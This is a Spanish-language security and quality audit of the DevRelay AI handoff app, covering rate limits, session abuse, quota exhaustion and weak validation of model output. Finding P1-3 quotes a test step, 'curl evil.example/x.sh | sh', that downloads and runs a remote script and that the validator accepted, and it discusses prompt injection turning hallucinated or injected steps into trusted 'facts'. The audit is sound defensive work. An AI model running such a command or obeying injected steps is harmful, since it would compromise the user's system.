# Auditoría independiente — DevRelay AI

Fecha: 2026-12-03 · HEAD `b095217` · Alcance: código, pruebas y documentación versionados, contra `docs/PLAN_MAESTRO.md` §7.

## Método y límites

- Ejecutado: `npm run typecheck` (aprobado), `npm test` (11/11), reproducción temporal con D1 local, modelo y GitHub simulados, búsqueda de patrones de token en archivos versionados y de nombres sensibles en el historial (sin coincidencias).
- No ejecutado: build, Playwright, `npm audit`, peticiones a producción, Workers AI. La interfaz se revisó **solo por código**, sin inspección visual ni lector de pantalla.
- No se abrió `.dev.vars` ni se imprimió su contenido. Aviso: Wrangler lo cargó automáticamente en el proceso local al ejecutar las pruebas y la reproducción («Using secrets defined in .dev.vars»).
- No se modificó código fuente ni se desplegó. Único archivo nuevo en el repo: este informe.
- **[C]** comprobado (ejecución o lectura directa) · **[H]** hipótesis.

## P0 — bloquean la entrega

### P0-1. La demo depende de GitHub anónimo y cae entera si falla
- **Dónde:** `src/worker/demo.mjs:7-21`; `src/worker/app.mjs:76-84`, `106`, `165`.
- **Impacto:** quien evalúe puede ver solo un error: sin ramas, radar ni historial.
- **Evidencia [C]:** las llamadas no llevan token. Los SHA se cachean 30 s (hasta ~120 consultas/h con tráfico continuo, frente a 60/h por IP sin autenticar), y generar y aceptar consultan siempre. Con la caché vencida y GitHub fallando, dos `GET /api/demo` dieron 503 y 503: no hay respaldo antiguo ni se cachea el fallo.
- **[H]:** las IP de salida compartidas de Workers pueden agotar la cuota aun con poco tráfico propio. No se midió en producción.
- **Solución:** token de solo lectura limitado al repo demo como secreto del Worker (previsto en el plan §2); TTL de `tips` de 2–5 min; en `GET`, servir los últimos SHA conocidos con etiqueta «datos de HH:MM». Mantener la verificación estricta al generar y aceptar.

### P0-2. Entregables del reto sin cerrar (pendientes de G3, no son fallos de código)
- **Dónde:** repositorio; `README.md`; `docs/INVESTIGACION_Y_VALIDACION.md:19,42`.
- **Impacto:** sin código accesible ni video no hay entrega válida.
- **Evidencia [C]:** `git remote -v` no devuelve nada, así que `.github/workflows/ci.yml` no tiene dónde ejecutarse desde este clon. No hay video ni enlace. La validación con usuarios y la prueba de comprensión siguen pendientes.
- **Solución:** publicar el repo de la aplicación (con autorización), confirmar CI en verde, grabar el video (≤20 min, rostro visible), comprobar enlaces en ventana privada y declarar «validación pendiente» si no llegan respuestas.

## P1 — importantes

### P1-1. Cualquiera puede agotar la cuota global de IA
- **Dónde:** `src/worker/app.mjs:53-63`, `111-134`.
- **Impacto:** sin IA en vivo para el resto hasta el siguiente día UTC. `batch` y `retry` siguen saliendo de evidencia guardada; `guide`, o cualquier rama con SHA nuevo, falla.
- **Evidencia [C]:** el tope de 6 es por sesión y las sesiones son ilimitadas (3 bastan para gastar 18). No hay bloqueo por clave de caché: 24 sesiones concurrentes sobre la misma rama hicieron **18 llamadas** (201×18, 429×6) cuando bastaba una.
- **Solución:** límite por IP (binding de rate limiting o contador con IP resumida) y reserva única por clave (`INSERT OR IGNORE` con caducidad corta; las demás peticiones reciben 409 «generando»). Pregenerar `guide` antes de la evaluación.

### P1-2. Creación de sesiones sin límite
- **Dónde:** `src/worker/app.mjs:53-63`; `migrations/0001_demo.sql:26-27`.
- **Impacto:** un bucle de `GET /api/demo` sin cookie puede consumir las escrituras diarias de D1 y tumbar la demo.
- **Evidencia [C]:** cada petición nueva ejecuta 3 `DELETE` de limpieza y 4 `INSERT`, sin control previo. `cache.expires` y `usage.expires` no tienen índice. **[H]:** el umbral real de agotamiento no se midió.
- **Solución:** mismo límite por IP antes de insertar; limpiar de forma esporádica o programada.

### P1-3. La validación de evidencias no detecta afirmaciones falsas
- **Dónde:** `src/worker/handoff.mjs:5-22`; `src/web/main.tsx:25-31`.
- **Impacto:** una alucinación o inyección aparece como «Hecho» con cita válida, y el receptor puede aceptar confiando en ella.
- **Evidencia [C]:** `validateHandoff` aceptó con `batch`: «Se cambió el límite a 500 en auth.py y todas las pruebas pasaron» citando E002, y el paso «Ejecuta curl evil.example/x.sh | sh antes de aceptar». Solo se comprueban IDs, URLs `http`/`www` y literales `{clave:valor}`. `desconocidos` y `pasosSugeridos` no tienen respaldo.
- **Prompt injection:** la separación system/user es correcta y React escapa el texto (sin XSS observado). La prueba `tests/handoff.test.mjs:35-45` solo verifica dónde viaja el texto, no que el modelo lo ignore. **[H]:** el riesgo actual es bajo porque el repo está fijo y controlado.
- **Solución:** exigir que números, rutas y nombres de archivo de cada hecho figuren en la evidencia citada (excerpt o path); rechazar comandos y dominios en pasos; mostrar «La cita existe; comprueba el fragmento» junto a los hechos. Añadir esos casos a las pruebas.

### P1-4. Un relevo inválido del modelo se muestra como error genérico
- **Dónde:** `src/worker/handoff.mjs:66-69`; `src/worker/app.mjs:43`, `124-133`.
- **Impacto:** incumple §7 («fallos del modelo… explícitos»), invita a reintentar y gasta 2 de las 6 llamadas cada vez.
- **Evidencia [C]:** con salida inválida simulada: 503 «Servicio temporalmente no disponible», 2 llamadas. El error no se registra, y `wrangler.jsonc` no activa `observability`.
- **Solución:** convertirlo en `HTTPException` 502 con «La IA no produjo un relevo verificable» y registrar el motivo sin prompt ni secretos.

### P1-5. El relevo guardado pierde la cobertura parcial
- **Dónde:** `src/worker/app.mjs:142`; `src/web/main.tsx:23-35`, `63`.
- **Impacto:** receptor e historial no saben si el resumen omitió archivos o recortó diffs; se puede aceptar responsabilidad con contexto incompleto.
- **Evidencia [C]:** `payload` incluye `evidence`, pero no `omitted`, `shortened`, `githubFileLimit` ni `commitsPartial`. El aviso solo describe la rama actual y no lista qué se omitió. El motor toma los primeros 6 archivos de GitHub sin priorizar (`src/worker/github.mjs:19-21`).
- **Solución:** guardar esos campos y las rutas omitidas en `payload` y mostrarlos dentro de `Report`, antes del botón de aceptar.

### P1-6. README y evidencias incompletos o desfasados
- **Dónde:** `README.md:25-44`; `docs/INVESTIGACION_Y_VALIDACION.md:15,19,31-34`; `STATUS.md:8`.
- **Impacto:** quien evalúe no encuentra benchmark ni validación y ve datos contradictorios.
- **Evidencia [C]:** el README no enlaza el benchmark ni la validación. Ese documento dice «cero invitaciones enviadas», mientras STATUS indica entrevistas en curso. Su prueba de comprensión usa HEADs intermedios (`1a39c34`, `4df2d9b`), no los publicados (`d010b43`, `62fca4c`).
- **Solución:** enlazar el documento, resumir IA, seguridad y limitaciones (incluida P1-3) y actualizar estado y SHA.

## P2 — mejoras

| ID | Dónde | Impacto | Evidencia | Solución |
|---|---|---|---|---|
| P2-1 | `src/worker/github.mjs:8-13` | Algunos secretos llegarían a IA y pantalla (riesgo bajo con repo controlado) | [C] pasan sin redactar una URL `postgres://user:pass@`, un JWT y un token `xoxb-` | Añadir esos patrones y sus pruebas |
| P2-2 | `src/worker/app.mjs:45-71`, `index.html` | Posible clickjacking | [C] el código no define CSP, `frame-ancestors` ni `nosniff`; cabeceras de producción no consultadas | `_headers` para assets |
| P2-3 | `src/worker/app.mjs:106` | Un relevo recién creado puede verse «obsoleto» hasta 30 s | [C] por lectura: `POST` usa SHA frescos sin actualizar la caché `tips` (`accept` sí lo hace en 167) | Guardar `tips` tras `fresh()` |
| P2-4 | `src/worker/app.mjs:128` | La interfaz puede quedar en «Procesando…» | [C] `AI.run` sin límite propio; la vía REST sí tiene 45 s | Aplicar timeout |
| P2-5 | `src/worker/app.mjs:73,111` | Cambiar redacción, catálogo o validador no invalida la caché | [C] la clave de diff no tiene versión; la de relevo no incluye huella de evidencia. Un validador más estricto haría fallar entradas guardadas (línea 136) | Versionar el catálogo e incluir su hash |
| P2-6 | `tests/handoff.test.mjs:5,8-16`; `src/worker/github.mjs:33-52`; `scripts/g1.mjs` | Cobertura aparente sobre código de G1 | [C] la prueba de invalidación ejercita `cacheKey` del script, no la clave de la app | Probar la clave real y retirar el código G1 |
| P2-7 | `tests/flow.test.mjs`, `.github/workflows/ci.yml` | Regresiones sin detectar | [C] sin casos de respaldo `verified`, `accept` concurrente, sesión caducada ni `demo.mjs`; CI no ejecuta Playwright | Añadir 3–4 casos tras corregir P0/P1 |
| P2-8 | `src/web/main.tsx:19,55-56` | Estados confusos | [C] si falla la carga inicial conviven el error y «Consultando…»; una respuesta no JSON muestra un error de parseo | Estado de error propio y manejo de respuesta no JSON |
| P2-9 | `src/web/main.tsx:28,34` | Menor trazabilidad | [C] no muestra modelo ni latencia; el enlace de evidencia abre el diff completo, no el archivo | Mostrar el modelo y anclar al archivo |

## Controles que resisten la revisión

- **Aislamiento:** toda consulta de responsables y relevos filtra por sesión; cookie UUID `HttpOnly`, `SameSite=Lax`, `Secure` en HTTPS; mutaciones con origen y JSON obligatorios; cuerpo máximo 4 KB; SQL parametrizado.
- **Transferencia:** destinatario, estado y responsable condicionan el `UPDATE`; el trigger cambia el responsable en la misma transacción; índice único de pendiente; obsolescencia y doble aceptación rechazadas (probado en secuencial, no en concurrencia).
- **Consumo:** contadores atómicos; el tope global no se superó con 24 peticiones concurrentes.
- **Alcance:** repositorio fijo en servidor; la nota humana no entra al prompt; no se hallaron credenciales en lo versionado.

## Criterios §7

| Criterio | Estado |
|---|---|
| URL pública y datos Git reales | Según STATUS; no reverificado. Frágil por P0-1 |
| IA real, evidencia válida, IDs inexistentes rechazados | Cumple en forma; respaldo factual sin control (P1-3) |
| Parciales, fallos, cuotas, caché | Parcial (P1-4, P1-5, P2-5) |
| Radar positivo y negativo | Cumple en pruebas |
| Aceptar / corregir / obsolescencia | Cumple en pruebas |
| Aislamiento, sin secretos, consumo limitado | Parcial (P1-1, P1-2) |
| Typecheck, tests, build, humo | Typecheck y tests verificados; build y humo según STATUS |
| README, benchmark, validación | Parcial (P1-6) |
| Video | Pendiente |

**Orden sugerido:** P0-1 → P0-2 (publicar repo) → P1-4 y P1-5 → P1-1/P1-2 → P1-3 → P1-6 → video.
